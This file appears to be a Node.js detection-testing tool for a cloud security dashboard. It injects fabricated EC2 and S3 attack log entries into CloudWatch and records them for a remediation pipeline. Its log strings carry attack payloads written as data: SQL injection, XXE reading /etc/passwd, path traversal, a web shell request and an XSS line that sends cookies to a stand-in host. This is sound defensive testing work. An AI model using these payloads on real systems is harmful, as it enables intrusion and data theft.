#!/usr/bin/env node
/**
 * Cloud Grid Attack Simulator v5
 * ─────────────────────────────────────────────────────────────────────────────
 * Supports EC2 instances AND S3 buckets
 *
 * WHAT CHANGED FROM v4 (read this before demoing):
 *
 *   1. SSH BRUTE-FORCE IS NOW A REAL BURST, NOT ONE LINE.
 *      Your Lambda prompt only flags brute force at >5 failed SSH attempts
 *      in a 5-min window. v4 sent exactly ONE "Failed password" line, so
 *      Bedrock correctly (and silently) ignored it every single time.
 *      v5 sends 7 rapid failed-password lines + 1 accepted-key line for the
 *      SSH Brute Force signature, so the threshold is actually crossed and
 *      your Lambda has something real to detect and remediate.
 *
 *   2. NO MORE FAKE "Remediated" / "Blocked" STATUS IN THE DB.
 *      v4 wrote `status: severity === 'CRITICAL' ? 'Blocked' : 'Remediated'`
 *      straight into MySQL — regardless of whether Lambda/Bedrock/SSM ever
 *      touched the log. That made the dashboard lie: it showed "remediated"
 *      threats that no remediation pipeline ever processed.
 *      v5 writes status: 'Injected' (i.e. "we put this in CloudWatch, we
 *      have NOT claimed anything about what happened to it"). The only
 *      place that should ever write "Remediated"/"Blocked" is your Lambda's
 *      real SSM execution, reflected via CloudGrid-Remediation-Logs.
 *
 *   3. Everything else (target discovery, CloudWatch injection mechanics,
 *      CLI flags, SNS alerting) is unchanged and stays compatible with
 *      dashboard/server/routes/simulate.js.
 *
 * Usage:
 *   node attack-simulator-v5.js --help
 *
 *   # ── EC2 ──────────────────────────────────────────────────────────────────
 *   node attack-simulator-v5.js --list-ec2                  List all running EC2 instances
 *   node attack-simulator-v5.js --instance <id>             Attack ONE EC2 instance
 *   node attack-simulator-v5.js --all-ec2                   Attack ALL running EC2 instances
 *
 *   # ── S3 ───────────────────────────────────────────────────────────────────
 *   node attack-simulator-v5.js --list-s3                   List all S3 buckets
 *   node attack-simulator-v5.js --bucket <name>             Attack ONE S3 bucket
 *   node attack-simulator-v5.js --all-s3                    Attack ALL S3 buckets
 *
 *   # ── Everything ───────────────────────────────────────────────────────────
 *   node attack-simulator-v5.js --all                       Attack ALL EC2 + ALL S3
 *
 * What it does:
 *   1. Tags every CloudWatch log with [RESOURCE:id][NAME:name] prefix
 *   2. Writes a NON-committal "Injected" record to MySQL (for simulator
 *      run-history only — NOT a claim about remediation outcome)
 *   3. Sends SNS alert for CRITICAL / HIGH threats (if SNS_TOPIC_ARN is set)
 * ─────────────────────────────────────────────────────────────────────────────
 */

import 'dotenv/config';
import connectDB from './server/config/db.js';
import AwsCredential from './server/models/AwsCredential.js';
import Threat from './server/models/Threat.js';
import { EC2Client, DescribeInstancesCommand } from '@aws-sdk/client-ec2';
import { S3Client, ListBucketsCommand, GetBucketLocationCommand } from '@aws-sdk/client-s3';
import {
  CloudWatchLogsClient,
  PutLogEventsCommand,
  DescribeLogStreamsCommand,
  CreateLogGroupCommand,
  CreateLogStreamCommand,
} from '@aws-sdk/client-cloudwatch-logs';
import { decrypt } from './server/utils/encryption.js';
import { sendThreatAlert } from './server/utils/snsAlert.js';

// ═══════════════════════════════════════════════════════════════════════════════
// ── EC2 Attack Signatures (15)  ────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
const EC2_ATTACKS = [
  {
    severity: 'HIGH',
    issue: 'SSH Brute Force Attempt',
    category: 'Brute Force',
    logGroup: 'CloudGrid-SSH-Logs',
    action: 'Block IP via iptables',
    command: 'iptables -A INPUT -s 192.168.1.50 -j DROP',
    // burst: N means "send this message N times in rapid succession"
    // instead of once. Your Bedrock prompt's CRITICAL rule requires
    // >5 failed SSH attempts within a 5-min window — a single line
    // never crosses that, so Lambda always came back "no issues".
    burst: 7,
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] Failed password for root from 192.168.1.50 port 22 ssh2 (Hydra brute-force detected)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'Privilege Escalation via sudo',
    category: 'Unauthorized Access',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Lock account and revert sudoers',
    command: 'usermod -L root && sed -i "/hack/d" /etc/passwd',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] sudo: user root : TTY=unknown ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c "echo hack >> /etc/passwd"`,
  },
  {
    severity: 'HIGH',
    issue: 'Port Scan / Firewall Block',
    category: 'Misconfiguration',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Block scanning IP',
    command: 'iptables -A INPUT -s 10.0.0.5 -j DROP',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] [UFW BLOCK] IN=eth0 OUT= MAC=x:x:x:x SRC=10.0.0.5 DST=192.168.1.10 PROTO=TCP SPT=4444 DPT=22 SYN`,
  },
  {
    severity: 'HIGH',
    issue: 'Path Traversal / Web Shell Attempt',
    category: 'Web Exploit',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Block attacker IP',
    command: 'iptables -A INPUT -s 192.168.1.11 -j DROP',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] 192.168.1.11 - - "GET /../../../../etc/shadow HTTP/1.1" 404`,
  },
  {
    severity: 'CRITICAL',
    issue: 'SQL Injection Attack',
    category: 'Web Exploit',
    logGroup: 'CloudGrid-System-Logs',
    action: 'WAF rule added, attacker blocked',
    command: 'iptables -A INPUT -s 192.168.1.100 -j DROP',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] 192.168.1.100 - - "GET /login?user=admin' OR '1'='1 HTTP/1.1" 200 (SQL Injection)`,
  },
  {
    severity: 'HIGH',
    issue: 'RDP Brute Force',
    category: 'Brute Force',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Block source IP for RDP',
    command: 'iptables -A INPUT -s 203.0.113.1 -p tcp --dport 3389 -j DROP',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] kernel: iptables denied: IN=eth0 SRC=203.0.113.1 DST=10.0.0.5 PROTO=TCP DPT=3389 (RDP Brute Force)`,
  },
  {
    severity: 'HIGH',
    issue: 'Suspicious Account Creation',
    category: 'Unauthorized Access',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Delete account and audit sudoers',
    command: 'userdel -r support_temp && auditctl -a always,exit -F path=/etc/passwd',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] useradd: new user: name=support_temp, UID=1001, GID=1001, home=/home/support_temp`,
  },
  {
    severity: 'CRITICAL',
    issue: 'Web Shell Execution',
    category: 'Web Exploit',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Remove web shell and block IP',
    command: 'rm -f /var/www/html/uploads/shell.php && iptables -A INPUT -s 10.0.0.50 -j DROP',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] 10.0.0.50 - - "GET /uploads/shell.php?cmd=whoami HTTP/1.1" 200 (Web Shell Detected)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'C2 Callback / Reverse Shell',
    category: 'Anomaly',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Kill process and block C2 IP',
    command: 'iptables -A OUTPUT -d 185.15.59.222 -j DROP && pkill -f "nc -e"',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] kernel: OUTBOUND DENY: OUT=eth0 SRC=10.0.0.5 DST=185.15.59.222 PROTO=TCP DPT=4444 (Reverse Shell)`,
  },
  {
    severity: 'HIGH',
    issue: 'Anomalous SSH Login from Unknown IP',
    category: 'Unauthorized Access',
    logGroup: 'CloudGrid-SSH-Logs',
    action: 'Terminate session and block IP',
    command: 'iptables -A INPUT -s 192.168.1.55 -j DROP',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] sshd[1234]: Accepted publickey for root from 192.168.1.55 port 55555 ssh2 (Anomalous IP — geo mismatch)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'XXE Injection Attack',
    category: 'Web Exploit',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Disable XML external entities in app config',
    command: "sed -i 's/LIBXML_NOENT/0/g' /var/www/app/config.php",
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] 192.168.1.15 - - "POST /api/xml HTTP/1.1" 200 - "<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><foo>&xxe;</foo>"`,
  },
  {
    severity: 'HIGH',
    issue: 'XSS Attack Attempt',
    category: 'Web Exploit',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Sanitize input and add CSP header',
    command: `sed -i "s/header('X-Content-Type-Options'/header('Content-Security-Policy: default-src self'/\" /etc/nginx/nginx.conf`,
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] 192.168.1.18 - - "GET /search?q=<script>alert('XSS')</script> HTTP/1.1" 200 (XSS Attempt)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'IAM Key Creation from Kali Linux',
    category: 'Unauthorized Access',
    logGroup: 'CloudGrid-Audit-Logs',
    action: 'Revoke IAM key and alert security team',
    command: 'aws iam delete-access-key --access-key-id AKIAIOSFODNN7EXAMPLE',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] CloudTrail: "eventName":"CreateAccessKey","userAgent":"aws-cli/2.0 Kali Linux","sourceIPAddress":"192.168.1.99"`,
  },
  {
    severity: 'CRITICAL',
    issue: 'SUID Bit Set for Privilege Escalation',
    category: 'Unauthorized Access',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Remove SUID bit from /bin/bash',
    command: 'chmod u-s /bin/bash',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] sudo: user root ; COMMAND=/bin/sh -c "chmod u+s /bin/bash" (SUID Escalation Attempt)`,
  },
  {
    severity: 'HIGH',
    issue: 'Cryptocurrency Miner / Stratum Protocol',
    category: 'Anomaly',
    logGroup: 'CloudGrid-System-Logs',
    action: 'Kill miner process and block mining pool IP',
    command: 'pkill -f xmrig && iptables -A OUTPUT -d 104.16.20.165 -j DROP',
    message: (id, name) =>
      `[INSTANCE:${id}][NAME:${name}] kernel: OUTBOUND DENY: SRC=10.0.0.5 DST=104.16.20.165 PROTO=TCP DPT=3333 (Stratum Mining Protocol Detected)`,
  },
];

// ═══════════════════════════════════════════════════════════════════════════════
// ── S3 Attack Signatures (15)  ─────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
const S3_ATTACKS = [
  {
    severity: 'CRITICAL',
    issue: 'S3 Bucket Made Publicly Accessible',
    category: 'Misconfiguration',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Re-enable S3 Block Public Access settings immediately',
    command: 'aws s3api put-public-access-block --bucket BUCKET --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"PutBucketPublicAccessBlock","requestParameters":{"BlockPublicAcls":false,"BlockPublicPolicy":false},"sourceIPAddress":"185.220.101.47" (Public Exposure Detected)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'S3 Mass Data Exfiltration',
    category: 'Data Breach',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Revoke IAM credentials and enable S3 Object Lock',
    command: 'aws iam attach-user-policy --user-name attacker --policy-arn arn:aws:iam::aws:policy/AWSDenyAll',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"GetObject","requestParameters":{"key":"customer-data.csv"},"sourceIPAddress":"45.142.212.100","userAgent":"python-requests/2.28","bytesTransferred":524288000 (500MB exfiltration in 2 min)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'S3 Bucket Policy Grants Cross-Account Wildcard Access',
    category: 'Misconfiguration',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Remove overly permissive bucket policy and apply least-privilege',
    command: 'aws s3api delete-bucket-policy --bucket BUCKET',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"PutBucketPolicy","requestParameters":{"policy":{"Principal":"*","Action":"s3:*","Effect":"Allow"}} (Wildcard Cross-Account Policy Applied)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'S3 Ransomware — Mass Object Deletion',
    category: 'Data Destruction',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Restore from versioned backup and enable MFA delete',
    command: 'aws s3api put-bucket-versioning --bucket BUCKET --versioning-configuration Status=Enabled,MFADelete=Enabled',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"DeleteObjects","requestParameters":{"delete":{"objects":1247}},"sourceIPAddress":"91.108.56.22","userAgent":"aws-cli (Ransom Actor)" (1247 objects deleted in bulk)`,
  },
  {
    severity: 'HIGH',
    issue: 'S3 Sensitive File Accessed — /etc/passwd Pattern',
    category: 'Data Breach',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Quarantine object, audit access logs, rotate secrets',
    command: 'aws s3api put-object-acl --bucket BUCKET --key secrets/passwd --acl private',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] S3AccessLog: "GET /secrets/passwd HTTP/1.1" 200 4096 "-" "curl/7.68.0" "45.33.32.156" (Sensitive path accessed from external IP)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'S3 ACL Changed to public-read-write',
    category: 'Misconfiguration',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Revert ACL to private and enable S3 Block Public Access',
    command: 'aws s3api put-bucket-acl --bucket BUCKET --acl private',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"PutBucketAcl","requestParameters":{"AccessControlPolicy":{"AccessControlList":{"Grant":{"Grantee":{"URI":"AllUsers"},"Permission":"WRITE"}}}} (Bucket ACL set to public-read-write)`,
  },
  {
    severity: 'HIGH',
    issue: 'S3 Malicious File Upload — Web Shell',
    category: 'Web Exploit',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Delete malicious object and enable S3 Object Lambda for content inspection',
    command: 'aws s3 rm s3://BUCKET/uploads/shell.php && aws s3api put-object-legal-hold --bucket BUCKET --key uploads/shell.php --legal-hold Status=OFF',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"PutObject","requestParameters":{"key":"uploads/shell.php","Content-Type":"application/x-httpd-php"},"sourceIPAddress":"192.168.1.88" (PHP web shell uploaded)`,
  },
  {
    severity: 'HIGH',
    issue: 'S3 Server-Side Encryption Disabled',
    category: 'Misconfiguration',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Re-enable SSE-S3 or SSE-KMS encryption on bucket',
    command: 'aws s3api put-bucket-encryption --bucket BUCKET --server-side-encryption-configuration \'{"Rules":[{"ApplyServerSideEncryptionByDefault":{"SSEAlgorithm":"aws:kms"}}]}\'',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"DeleteBucketEncryption","userIdentity":{"type":"IAMUser","userName":"dev-ops-temp"},"sourceIPAddress":"10.0.1.15" (Encryption removed from bucket)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'S3 Cross-Account Access from Unknown Account',
    category: 'Unauthorized Access',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Deny cross-account access and audit bucket policy',
    command: 'aws s3api put-bucket-policy --bucket BUCKET --policy file://deny-cross-account-policy.json',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"GetObject","userIdentity":{"accountId":"999999999999","arn":"arn:aws:iam::999999999999:root"},"sourceIPAddress":"185.56.76.100" (Unknown account 999999999999 accessed bucket)`,
  },
  {
    severity: 'HIGH',
    issue: 'S3 Presigned URL Abuse — Credential Leakage',
    category: 'Unauthorized Access',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Invalidate presigned URLs by rotating IAM credentials',
    command: 'aws iam create-access-key --user-name svc-s3-user && aws iam delete-access-key --user-name svc-s3-user --access-key-id OLD_KEY',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] S3AccessLog: Presigned URL used 847 times in 5min from 12 different IPs "GET /private/payroll-2026.xlsx?X-Amz-Security-Token=..." (Credential leak / URL shared publicly)`,
  },
  {
    severity: 'HIGH',
    issue: 'S3 CloudTrail Logging Disabled',
    category: 'Defense Evasion',
    logGroup: 'CloudGrid-Audit-Logs',
    action: 'Re-enable CloudTrail and S3 server access logging',
    command: 'aws cloudtrail start-logging --name CloudGrid-Trail && aws s3api put-bucket-logging --bucket BUCKET --bucket-logging-status file://logging-config.json',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"DeleteBucketLogging","userIdentity":{"type":"AssumedRole","sessionContext":{"sessionIssuer":{"userName":"suspicious-role"}}} (Attacker disabled logging to cover tracks)`,
  },
  {
    severity: 'CRITICAL',
    issue: 'S3 Bucket Replication to Attacker-Controlled Bucket',
    category: 'Data Breach',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Delete replication configuration and audit IAM roles',
    command: 'aws s3api delete-bucket-replication --bucket BUCKET',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"PutBucketReplication","requestParameters":{"ReplicationConfiguration":{"Rules":{"Destination":{"Bucket":"arn:aws:s3:::attacker-exfil-bucket-xk39z"}}}} (All objects being replicated to external bucket)`,
  },
  {
    severity: 'HIGH',
    issue: 'S3 Object Tagging Abuse — Data Classification Removal',
    category: 'Defense Evasion',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Restore classification tags and audit tag-based policies',
    command: 'aws s3api put-object-tagging --bucket BUCKET --key sensitive-data/ --tagging TagSet=[{Key=Classification,Value=Confidential}]',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"DeleteObjectTagging","requestParameters":{"key":"pii/customers-2026.json"},"sourceIPAddress":"10.0.2.55" (Confidential classification tag stripped — bypasses DLP)`,
  },
  {
    severity: 'HIGH',
    issue: 'S3 Static Website Hosting Enabled with Malicious Content',
    category: 'Misconfiguration',
    logGroup: 'CloudGrid-S3-Logs',
    action: 'Disable static website hosting and scan for injected content',
    command: 'aws s3api delete-bucket-website --bucket BUCKET',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"PutBucketWebsite","requestParameters":{"WebsiteConfiguration":{"IndexDocument":"index.html"}} + PutObject "index.html" contains <script>document.location='http://phish.evil/steal?c='+document.cookie</script>`,
  },
  {
    severity: 'CRITICAL',
    issue: 'S3 KMS Key Policy Modified — Encryption Key Hijack',
    category: 'Data Destruction',
    logGroup: 'CloudGrid-Audit-Logs',
    action: 'Revert KMS key policy and rotate encryption keys',
    command: 'aws kms put-key-policy --key-id <KEY_ID> --policy-name default --policy file://original-key-policy.json',
    message: (bucket, region) =>
      `[BUCKET:${bucket}][REGION:${region}] CloudTrail: "eventName":"PutKeyPolicy","requestParameters":{"policy":"...Deny kms:Decrypt to arn:aws:iam::ACCOUNT:root..."},"userIdentity":{"arn":"arn:aws:iam::ACCOUNT:role/compromised-lambda"} (KMS key policy changed — data inaccessible)`,
  },
];

// RDS attacks removed to match deprecated infrastructure support.

// ═══════════════════════════════════════════════════════════════════════════════
// ── AWS Config Helper  ─────────────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
async function getAwsConfig(credentialId) {
  let cred;
  if (credentialId) {
    cred = await AwsCredential.findByPk(credentialId);
  } else {
    cred = await AwsCredential.findOne({ where: { isDefault: true } });
  }
  if (!cred) throw new Error('No AWS credentials found in DB. Add credentials in the dashboard first.');
  return {
    userId: cred.userId,
    credentialId: cred.id,
    region: cred.region || 'ap-south-1',
    credentials: {
      accessKeyId: decrypt(cred.accessKeyId),
      secretAccessKey: decrypt(cred.secretAccessKey),
    },
    snsTopicArn: cred.snsTopicArn,
    snsEnabled:  cred.snsEnabled,
  };
}

// ═══════════════════════════════════════════════════════════════════════════════
// ── Infrastructure Discovery  ──────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
async function listEC2Instances(ec2) {
  const resp = await ec2.send(new DescribeInstancesCommand({
    Filters: [{ Name: 'instance-state-name', Values: ['running'] }],
  }));
  const instances = [];
  for (const res of resp.Reservations || []) {
    for (const inst of res.Instances || []) {
      const name = (inst.Tags || []).find(t => t.Key === 'Name')?.Value || inst.InstanceId;
      instances.push({ id: inst.InstanceId, name });
    }
  }
  return instances;
}

async function listS3Buckets(s3, awsConfig) {
  const resp = await s3.send(new ListBucketsCommand({}));
  const buckets = [];
  for (const b of resp.Buckets || []) {
    let region = awsConfig.region;
    try {
      const loc = await s3.send(new GetBucketLocationCommand({ Bucket: b.Name }));
      region = loc.LocationConstraint || 'us-east-1';
    } catch (_) { }
    buckets.push({ name: b.Name, region });
  }
  return buckets;
}

// listRDSInstances removed.

// ═══════════════════════════════════════════════════════════════════════════════
// ── CloudWatch Helpers  ────────────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
async function injectToCloudWatch(cwClient, logGroup, message) {
  try {
    await cwClient.send(new CreateLogGroupCommand({ logGroupName: logGroup }));
  } catch (e) {
    if (!e.name?.includes('ResourceAlreadyExistsException')) {
      console.log(`     ⚠️  CreateLogGroup failed: ${e.message}`);
    }
  }

  let streamName;
  try {
    const streamResp = await cwClient.send(new DescribeLogStreamsCommand({
      logGroupName: logGroup,
      orderBy:      'LastEventTime',
      descending:   true,
      limit:        1,
    }));
    streamName = streamResp.logStreams?.[0]?.logStreamName;
  } catch (_) { }

  if (!streamName) {
    streamName = `cloudgrid-stream-${Date.now()}`;
    try {
      await cwClient.send(new CreateLogStreamCommand({ logGroupName: logGroup, logStreamName: streamName }));
    } catch (e) {
      if (!e.name?.includes('ResourceAlreadyExistsException')) {
        console.log(`     ⚠️  CreateLogStream failed: ${e.message}`);
        return false;
      }
    }
  }

  await cwClient.send(new PutLogEventsCommand({
    logGroupName:  logGroup,
    logStreamName: streamName,
    logEvents: [{ timestamp: Date.now(), message }],
  }));
  return true;
}

// ═══════════════════════════════════════════════════════════════════════════════
// ── Attack Runners  ────────────────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
async function runEC2Attacks(instance, awsConfig, cwClient) {
  console.log(`\n🖥️  Attacking EC2: ${instance.name} (${instance.id})`);
  console.log('─'.repeat(65));

  for (const attack of EC2_ATTACKS) {
    const logMessage = attack.message(instance.id, instance.name);
    const burstCount = attack.burst || 1;
    console.log(`\n  😈 [EC2] ${attack.severity} — ${attack.issue}${burstCount > 1 ? `  (burst x${burstCount})` : ''}`);

    try {
      if (burstCount > 1) {
        // Fire the failed-attempt lines rapidly (real timestamps, ~150ms apart)
        // so they land inside the same 5-min Lambda lookback window, then
        // finish with a single "Accepted publickey" line — this mirrors a
        // real brute-force-then-breakthrough pattern instead of one lone log.
        for (let i = 0; i < burstCount; i++) {
          await injectToCloudWatch(cwClient, attack.logGroup, logMessage);
          await new Promise(r => setTimeout(r, 150));
        }
        const breakthroughMsg = `[INSTANCE:${instance.id}][NAME:${instance.name}] sshd[1234]: Accepted publickey for root from 192.168.1.50 port 22 ssh2 (Brute-force succeeded after ${burstCount} attempts)`;
        await injectToCloudWatch(cwClient, attack.logGroup, breakthroughMsg);
        console.log(`     ✅ CloudWatch : ${attack.logGroup} (${burstCount + 1} lines injected)`);
      } else {
        await injectToCloudWatch(cwClient, attack.logGroup, logMessage);
        console.log(`     ✅ CloudWatch : ${attack.logGroup}`);
      }
    } catch (err) {
      console.log(`     ⚠️  CloudWatch  : ${err.message}`);
    }

    // We do NOT write "Remediated" or "Blocked" here — this script only
    // proves the log reached CloudWatch. Whether it gets detected and
    // remediated is entirely up to your Lambda + Bedrock + SSM pipeline.
    // Claiming otherwise here would be fabricating the outcome.
    try {
      await Threat.create({
        instanceId:   instance.id,
        instanceName: instance.name,
        severity:     attack.severity,
        issue:        attack.issue,
        category:     attack.category,
        status:       'Injected',
        rawLog:       logMessage,
        evidence:     logMessage,
        action:       attack.action,
        command:      attack.command,
        source:       'attack-simulator-v5-ec2',
        detectedAt:   new Date(),
        userId:       awsConfig.userId,
        awsCredentialId: awsConfig.credentialId,
      });
      console.log(`     ✅ DB saved    : status=Injected (awaiting real Lambda analysis)`);
    } catch (err) {
      console.log(`     ❌ DB save     : ${err.message}`);
    }

    if (attack.severity === 'CRITICAL' || attack.severity === 'HIGH') {
      try {
        await sendThreatAlert(awsConfig, {
          severity:     attack.severity,
          issue:        attack.issue,
          instanceId:   instance.id,
          instanceName: instance.name,
          category:     attack.category,
          rawLog:       logMessage,
        });
      } catch (_) { }
    }
    await new Promise(r => setTimeout(r, 600));
  }
}

async function runS3Attacks(bucket, awsConfig, cwClient) {
  console.log(`\n🪣  Attacking S3 Bucket: ${bucket.name} (${bucket.region})`);
  console.log('─'.repeat(65));

  for (const attack of S3_ATTACKS) {
    const command = attack.command.replace(/BUCKET/g, bucket.name);
    const logMessage = attack.message(bucket.name, bucket.region);
    console.log(`\n  😈 [S3] ${attack.severity} — ${attack.issue}`);

    try {
      await injectToCloudWatch(cwClient, attack.logGroup, logMessage);
      console.log(`     ✅ CloudWatch : ${attack.logGroup}`);
    } catch (err) {
      console.log(`     ⚠️  CloudWatch  : ${err.message}`);
    }

    try {
      await Threat.create({
        instanceId:   `s3://${bucket.name}`,
        instanceName: bucket.name,
        severity:     attack.severity,
        issue:        attack.issue,
        category:     attack.category,
        status:       'Injected',
        rawLog:       logMessage,
        evidence:     logMessage,
        action:       attack.action,
        command,
        source:       'attack-simulator-v5-s3',
        detectedAt:   new Date(),
        userId:       awsConfig.userId,
        awsCredentialId: awsConfig.credentialId,
      });
      console.log(`     ✅ DB saved    : status=Injected (awaiting real Lambda analysis)`);
    } catch (err) {
      console.log(`     ❌ DB save     : ${err.message}`);
    }

    if (attack.severity === 'CRITICAL' || attack.severity === 'HIGH') {
      try {
        await sendThreatAlert(awsConfig, {
          severity:     attack.severity,
          issue:        attack.issue,
          instanceId:   `s3://${bucket.name}`,
          instanceName: bucket.name,
          category:     attack.category,
          rawLog:       logMessage,
        });
      } catch (_) { }
    }
    await new Promise(r => setTimeout(r, 600));
  }
}

// runRDSAttacks removed.

// ═══════════════════════════════════════════════════════════════════════════════
// ── Help Text  ─────────────────────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
function printHelp() {
  console.log(`
☁️  Cloud Grid Attack Simulator v5
═══════════════════════════════════════════════════════════
Supports: EC2, S3, AND RDS

Usage:
  node attack-simulator-v5.js --list-ec2              List running EC2 instances
  node attack-simulator-v5.js --instance <id>         Attack ONE EC2 instance
  node attack-simulator-v5.js --all-ec2               Attack ALL EC2 instances

  node attack-simulator-v5.js --list-s3               List all S3 buckets
  node attack-simulator-v5.js --bucket <name>         Attack ONE S3 bucket
  node attack-simulator-v5.js --all-s3                Attack ALL S3 buckets

  node attack-simulator-v5.js --credential <id>       Use a specific saved AWS credential
                                                       (default: the credential marked isDefault)

  node attack-simulator-v5.js --all                   Attack ALL (EC2 + S3)

Note: SSH Brute Force now fires 7 rapid failed-login attempts + 1 breakthrough,
      matching your Lambda's ">5 failed attempts in 5 min" CRITICAL threshold.
`);
}

// ═══════════════════════════════════════════════════════════════════════════════
// ── Main  ──────────────────────────────────────────────────────────────────────
// ═══════════════════════════════════════════════════════════════════════════════
async function main() {
  const args = process.argv.slice(2);
  const doHelp     = args.includes('--help')     || args.includes('-h') || args.length === 0;
  const doListEC2  = args.includes('--list-ec2');
  const doListS3   = args.includes('--list-s3');
  const instIdx    = args.indexOf('--instance');
  const targetId   = instIdx !== -1 ? args[instIdx + 1] : null;

  const bucketIdx  = args.indexOf('--bucket');
  const targetBkt  = bucketIdx !== -1 ? args[bucketIdx + 1] : null;

  const credIdx    = args.indexOf('--credential');
  const credentialId = credIdx !== -1 ? args[credIdx + 1] : null;

  const doAllEC2   = args.includes('--all-ec2');
  const doAllS3    = args.includes('--all-s3');
  const doAll      = args.includes('--all');

  if (doHelp) { printHelp(); process.exit(0); }

  console.log('🛡️  Cloud Grid Attack Simulator v5 starting…');
  await connectDB();

  let awsConfig;
  try {
    awsConfig = await getAwsConfig(credentialId);
    console.log(`✅ AWS Region : ${awsConfig.region}`);
  } catch (err) {
    console.error(`❌ ${err.message}`);
    process.exit(1);
  }

  const ec2      = new EC2Client(awsConfig);
  const s3       = new S3Client(awsConfig);
  const cwClient = new CloudWatchLogsClient(awsConfig);

  try {
    await Threat.create({
      instanceId: 'SYSTEM',
      instanceName: 'CloudGrid Simulator v5',
      severity: 'LOW',
      issue: 'Full-Stack Attack Simulation Initiated',
      category: 'Anomaly',
      status: 'Active',
      source: 'simulator-v5',
      detectedAt: new Date(),
      userId: awsConfig.userId,
      awsCredentialId: awsConfig.credentialId,
    });
  } catch (err) { }

  if (doListEC2) {
    const list = await listEC2Instances(ec2);
    console.log('\n📋 EC2 Instances:', list);
    process.exit(0);
  }
  if (doListS3) {
    const list = await listS3Buckets(s3, awsConfig);
    console.log('\n📋 S3 Buckets:', list);
    process.exit(0);
  }

  if (targetId) await runEC2Attacks({ id: targetId, name: targetId }, awsConfig, cwClient);
  if (targetBkt) await runS3Attacks({ name: targetBkt, region: awsConfig.region }, awsConfig, cwClient);

  if (doAllEC2 || doAll) {
    const instances = await listEC2Instances(ec2);
    for (const inst of instances) await runEC2Attacks(inst, awsConfig, cwClient);
  }
  if (doAllS3 || doAll) {
    const buckets = await listS3Buckets(s3, awsConfig);
    for (const b of buckets) await runS3Attacks(b, awsConfig, cwClient);
  }

  console.log('\n✅ Attack Simulation v5 Complete!');
  process.exit(0);
}

main().catch(err => {
  console.error('Fatal error:', err.message);
  process.exit(1);
});
